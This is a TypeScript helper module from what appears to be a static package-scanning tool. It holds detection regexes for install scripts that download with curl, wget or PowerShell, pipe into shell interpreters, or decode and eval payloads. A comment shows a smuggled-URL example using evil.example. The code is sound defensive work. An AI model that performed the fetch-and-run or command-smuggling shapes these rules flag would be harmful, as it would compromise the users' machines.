import { PRODUCT_NAME, REPO_URL } from "./brand.js";
import { VERSION } from "./version.js";

export const USER_AGENT = `${PRODUCT_NAME}/${VERSION} (+${REPO_URL})`;

export const BASE_LIMITATIONS = [
  `Static analysis only. ${PRODUCT_NAME} does not clone, install, or execute the target.`,
  "A score is a heuristic, not a guarantee of safety and not proof of malice.",
  "This is not legal advice and not an accusation by itself.",
];

export function ageDays(iso: string | undefined, now: Date): number | undefined {
  if (!iso) return undefined;
  const time = Date.parse(iso);
  if (Number.isNaN(time)) return undefined;
  return Math.max(0, Math.floor((now.getTime() - time) / 86_400_000));
}

export function asRecord(value: unknown): Record<string, unknown> | null {
  if (typeof value === "object" && value !== null && !Array.isArray(value)) {
    return value as Record<string, unknown>;
  }
  return null;
}

export function asArray(value: unknown): unknown[] {
  return Array.isArray(value) ? value : [];
}

export function asString(value: unknown): string | undefined {
  return typeof value === "string" ? value : undefined;
}

export function asNumber(value: unknown): number | undefined {
  return typeof value === "number" && Number.isFinite(value) ? value : undefined;
}

export function asBool(value: unknown): boolean | undefined {
  return typeof value === "boolean" ? value : undefined;
}

export function unique(values: string[]): string[] {
  return [...new Set(values.filter((value) => value.length > 0))];
}

/** `total` gives "2 of 10 packages were not checked". */
export function notCheckedText(count: number, kind: string | undefined, total?: number): string {
  const isPackage = kind === "npm" || kind === "pypi";
  const one = isPackage ? "package" : "address";
  const many = isPackage ? "packages" : "addresses";
  const noun = (total ?? count) === 1 ? one : many;
  return `${count}${total === undefined ? "" : ` of ${total}`} ${noun} ${count === 1 ? "was" : "were"} not checked`;
}

export function redact(value: string): string {
  return value
    .replace(/(https:\/\/discord\.com\/api\/webhooks\/\d+\/)[\w-]+/gi, "$1…")
    .replace(/(https:\/\/api\.telegram\.org\/bot\d+:)[\w-]+/gi, "$1…");
}

export function snippetAround(text: string, index: number, length: number): string {
  const start = Math.max(0, index - 48);
  const end = Math.min(text.length, index + Math.max(length, 1) + 48);
  const slice = redact(text.slice(start, end).replace(/\s+/g, " ")).slice(0, 180);
  return `${start > 0 ? "…" : ""}${slice}${end < text.length ? "…" : ""}`;
}

export function htmlToText(html: string): string {
  const hrefs = [...html.matchAll(/href\s*=\s*["']([^"']+)["']/gi)].map((match) => match[1] ?? "").slice(0, 40);
  const visible = html
    .replace(/<script[\s\S]*?<\/script>/gi, " ")
    .replace(/<style[\s\S]*?<\/style>/gi, " ")
    .replace(/<[^>]+>/g, " ")
    .replace(/&nbsp;/gi, " ")
    .replace(/&amp;/gi, "&")
    .replace(/&lt;/gi, "<")
    .replace(/&gt;/gi, ">")
    .replace(/\s+/g, " ")
    .trim();
  return `${visible}\n${hrefs.join("\n")}`.trim();
}

export function extractHttpUrls(text: string): string[] {
  const found: string[] = [];
  for (const match of text.matchAll(/https?:\/\/[^\s<>"'`)\]]+/gi)) {
    const candidate = match[0].replace(/[.,;:!?]+$/, "");
    try {
      const url = new URL(candidate);
      if (url.protocol === "http:" || url.protocol === "https:") found.push(url.toString());
    } catch {
      // Ignore text that only looks a bit like a URL.
    }
  }
  return unique(found);
}

export function buildCorpus(texts: Record<string, string>): string {
  return ["readme", "description", "pageText", "files", "packageScripts", "fileNames"]
    .map((key) => texts[key] ?? "")
    .filter((part) => part.length > 0)
    .join("\n\n")
    .slice(0, 200_000);
}

/**
 * Benign install scripts shipped by real native-addon and tooling packages.
 *
 * Each pattern is anchored, so it only matches a segment that is *only* that
 * command. That matters: an allowlisted command must not be able to smuggle a
 * second, hostile command through the same script.
 */
const MAX_INSTALL_FLAGS = 24;
const INSTALL_FLAG = String.raw`(?:\s+--[\w-]+(?:=[\w.+~/-]+)?)`;

const BENIGN_INSTALL_COMMANDS: RegExp[] = [
  /^node-gyp\s+rebuild(?:\s+--(?:release|debug)){0,4}$/i,
  new RegExp(String.raw`^node-gyp-build${INSTALL_FLAG}{0,${MAX_INSTALL_FLAGS}}$`, "i"),
  new RegExp(String.raw`^prebuild-install${INSTALL_FLAG}{0,${MAX_INSTALL_FLAGS}}$`, "i"),
  new RegExp(String.raw`^node-pre-gyp\s+install${INSTALL_FLAG}{0,${MAX_INSTALL_FLAGS}}$`, "i"),
  new RegExp(String.raw`^cmake-js\s+(?:compile|rebuild)${INSTALL_FLAG}{0,${MAX_INSTALL_FLAGS}}$`, "i"),
  /^opencollective-postinstall$/i,
  /^husky\s+install$/i,
];

/**
 * Values that must never ride along on an allowlisted command. A URL, a command
 * substitution or an escaped `${...}` turns a benign-looking invocation into an
 * arbitrary fetch or execution, and the anchored command patterns alone would
 * not notice (`prebuild-install --tag-prefix=https://evil.example/x`).
 */
const UNSAFE_IN_BENIGN = /:\/\/|\$\(|`|\$\{|<\(|>\(|\$'/;

/** True for a shell pipe (`|`) but not logical-or (`||`). */
function scriptIncludesPipe(script: string): boolean {
  return script.replace(/\|\|/g, "").includes("|");
}

function splitInstallScript(script: string): string[] {
  return script
    .split(/&&|\|\||;|\n|&/)
    .map((segment) => segment.trim())
    .filter((segment) => segment.length > 0);
}

/** `sh -c '...'` and `bash -c "..."` only wrap the command; check what is inside. */
function unwrapShell(segment: string): string {
  const match = /^(?:sh|bash|zsh)\s+-c\s+(?:"([\s\S]*)"|'([\s\S]*)')$/i.exec(segment.trim());
  return match ? (match[1] ?? match[2] ?? "").trim() : segment.trim();
}

function isBenignSegment(segment: string): boolean {
  const command = segment.trim();
  if (!command) return false;
  return BENIGN_INSTALL_COMMANDS.some((pattern) => pattern.test(command));
}

/**
 * True when an install script is nothing but known native-addon bootstrap work.
 *
 * - Pipes are never allowlisted: `prebuild-install | sh` is not a build step.
 * - A whole-script `sh -c '...'` wrapper is unwrapped before splitting, so a
 *   quoted chain like `sh -c 'prebuild-install && node-gyp rebuild'` is judged
 *   on its contents instead of being torn apart by the splitter.
 * - Package-owned JavaScript (`node scripts/install.js`) is deliberately *not*
 *   allowlisted: the filename says nothing about what the file does.
 */
export function isBenignInstallScript(script: string): boolean {
  const text = script.trim();
  if (!text || UNSAFE_IN_BENIGN.test(text)) return false;

  const unwrapped = unwrapShell(text);
  if (unwrapped !== text) return isBenignInstallScript(unwrapped);

  if (scriptIncludesPipe(text)) return false;
  const segments = splitInstallScript(text);
  if (segments.length === 0) return false;
  return segments.every(isBenignSegment);
}

/** Why an install script is more than a normal native-addon build. */
export function networkScriptReason(script: string): string | null {
  if (isBenignInstallScript(script)) return null;
  // A mention of PowerShell or curl in a sentence is not an invocation.
  if (/(?:^|[&|;`\n]|&&|\|\|)\s*(?:curl|wget|busybox)\b/i.test(script)) return "downloads via a shell tool";
  if (/\b(?:curl|wget)\s+[^\n;]*https?:\/\//i.test(script)) return "downloads via a shell tool";
  if (/\bpowershell(?:\.exe)?\s+-/i.test(script) || /\binvoke-webrequest\b/i.test(script)) return "downloads via a shell tool";
  if (/https?:\/\//i.test(script)) return "contains a URL";
  if (/base64\s+-d|\batob\s*\(|\beval\s*\(|child_process|bash\s+-c|sh\s+-c/i.test(script)) {
    return "decodes or evaluates a payload";
  }
  // Last: a pipe into an interpreter is a fetch-and-run shape even when the
  // download half is not a tool we recognise. `||` is logical-or, not a pipe.
  // The interpreter may be path-qualified (`| /bin/sh`) or a Windows `.exe`.
  if (
    /\|&?\s*(?:(?:sudo|xargs)\s+)*(?:[A-Za-z]:)?[\\/]?(?:[\w.\-]+[\\/])*(?:env\s+)?(?:busybox(?:\s+sh)?|sh|bash|zsh|dash|node|python[0-9.]*|perl|ruby|powershell|pwsh|cmd)(?:\.exe)?\b/i.test(
      script.replace(/\|\|/g, "  "),
    )
  ) {
    return "pipes into an interpreter";
  }
  // Command substitution can fetch or execute without any tool we recognise.
  if (/`|\$\(|<\(|>\(|\$'/.test(script)) return "contains a command substitution";
  return null;
}

export function bytesToText(bytes: Uint8Array): string {
  return new TextDecoder("utf-8", { fatal: false }).decode(bytes);
}

export function looksBinary(bytes: Uint8Array): boolean {
  const sample = bytes.subarray(0, 4000);
  for (const byte of sample) {
    if (byte === 0) return true;
  }
  return false;
}
